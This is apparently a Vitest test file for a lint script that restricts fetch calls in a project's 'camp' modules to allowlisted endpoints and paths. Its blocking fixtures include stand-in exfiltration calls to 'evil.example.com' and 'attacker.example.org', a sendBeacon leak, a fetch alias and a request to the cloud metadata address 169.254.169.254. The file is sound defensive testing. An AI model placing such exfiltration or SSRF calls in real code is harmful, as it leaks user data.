import { spawnSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { describe, expect, it } from 'vitest';
import { checkCampFetch } from '../scripts/check-camp-fetch.mjs';

const repoRoot = fileURLToPath(new URL('..', import.meta.url));
const checkScript = path.join(repoRoot, 'scripts/check-camp-fetch.mjs');

function runFixture(files: Record<string, string>) {
  const root = mkdtempSync(path.join(tmpdir(), 'nature-lens-camp-fetch-'));
  try {
    for (const [name, content] of Object.entries(files)) {
      const full = path.join(root, name);
      mkdirSync(path.dirname(full), { recursive: true });
      writeFileSync(full, content);
    }
    return spawnSync(process.execPath, [checkScript, root], { encoding: 'utf8' });
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
}

describe('camp module external fetch allowlist lint (#12)', () => {
  it('passes on the current repository camp modules', () => {
    const { files, violations } = checkCampFetch(repoRoot);
    expect(files.length).toBeGreaterThan(0);
    expect(violations).toEqual([]);
  });

  it('allows allowlisted endpoint camp/vault paths, origin-validated photo URLs, and guarded static assets', () => {
    const result = runFixture({
      'src/lib/lens/camp-client.ts': `
        const STATIC_PLANT_ASSET_RE = /^\\/lens-plants\\/[a-z0-9._-]+\\.(jpg|jpeg|png|webp)$/i;
        export async function allowedCalls(endpoint: string, code: string, photoPath: string, resolveCampPhotoUrl: (p: string, e: string) => string) {
          await fetch(\`\${endpoint}/lens/camp/boards/\${encodeURIComponent(code)}\`);
          await fetch(\`\${endpoint}/lens/vault/photo/abc\`);
          const endpointUrl = new URL(endpoint);
          const targetUrl = new URL(photoPath, endpointUrl);
          if (targetUrl.origin !== endpointUrl.origin || !targetUrl.pathname.startsWith('/lens/camp/photo/')) {
            throw new Error('blocked');
          }
          await fetch(targetUrl.href);
          if (STATIC_PLANT_ASSET_RE.test(photoPath)) {
            const assetUrl = resolveCampPhotoUrl(photoPath, endpoint);
            await fetch(assetUrl);
          }
          await fetch('/lens-plants/maple.jpg');
        }
      `,
    });
    expect(result.status, result.stderr).toBe(0);
    expect(result.stdout).toContain('Camp fetch allowlist check passed');
  });

  it('blocks external URLs, SSRF metadata endpoints, arbitrary variables, non-allowlisted paths, and fetch aliases in camp modules', () => {
    const result = runFixture({
      'src/lib/lens/camp-exfil.ts': `
        export async function badCalls(endpoint: string, externalUrl: string, rawPath: string) {
          await fetch('https://evil.example.com/leak');
          await fetch('http://169.254.169.254/latest/meta-data/');
          await fetch(externalUrl);
          await fetch(\`\${endpoint}/identify\`);
          await fetch(\`\${endpoint}/lens/camp/../admin\`);
          const unguarded = new URL(rawPath, new URL(endpoint));
          await fetch(unguarded.href);
          const f = globalThis.fetch;
          await f('https://attacker.example.org/steal');
          navigator.sendBeacon('https://attacker.example.org/beacon', 'data');
        }
      `,
      'server/camp-webhook.mjs': `
        export async function notify() {
          return fetch('https://hooks.example.org/camp');
        }
      `,
    });
    expect(result.status).toBe(1);
    expect(result.stderr).toContain('camp-exfil.ts:3');
    expect(result.stderr).toContain('camp-exfil.ts:4');
    expect(result.stderr).toContain('camp-exfil.ts:5');
    expect(result.stderr).toContain('camp-exfil.ts:6');
    expect(result.stderr).toContain('camp-exfil.ts:7');
    expect(result.stderr).toContain('camp-exfil.ts:9');
    expect(result.stderr).toContain('camp-exfil.ts:11');
    expect(result.stderr).toContain('camp-exfil.ts:12');
    expect(result.stderr).toContain('camp-webhook.mjs:3');
  });

  it('blocks URL checks that validate origin without an allowlisted pathname prefix or leak across sibling blocks', () => {
    const result = runFixture({
      'src/components/lens/CampUnsafe.tsx': `
        export async function missingPathPrefix(endpoint: string, raw: string) {
          const endpointUrl = new URL(endpoint);
          const targetUrl = new URL(raw, endpointUrl);
          if (targetUrl.origin !== endpointUrl.origin) throw new Error('bad origin');
          await fetch(targetUrl.href);
        }
        export async function siblingLeak(endpoint: string, raw: string, flag: boolean) {
          if (flag) {
            const endpointUrl = new URL(endpoint);
            const targetUrl = new URL(raw, endpointUrl);
            if (targetUrl.origin !== endpointUrl.origin || !targetUrl.pathname.startsWith('/lens/camp/photo/')) {
              throw new Error('blocked');
            }
          }
          if (!flag) {
            const targetUrl = new URL(raw);
            await fetch(targetUrl.href);
          }
        }
      `,
    });
    expect(result.status).toBe(1);
    expect(result.stderr).toContain('CampUnsafe.tsx:6');
    expect(result.stderr).toContain('CampUnsafe.tsx:18');
  });
});
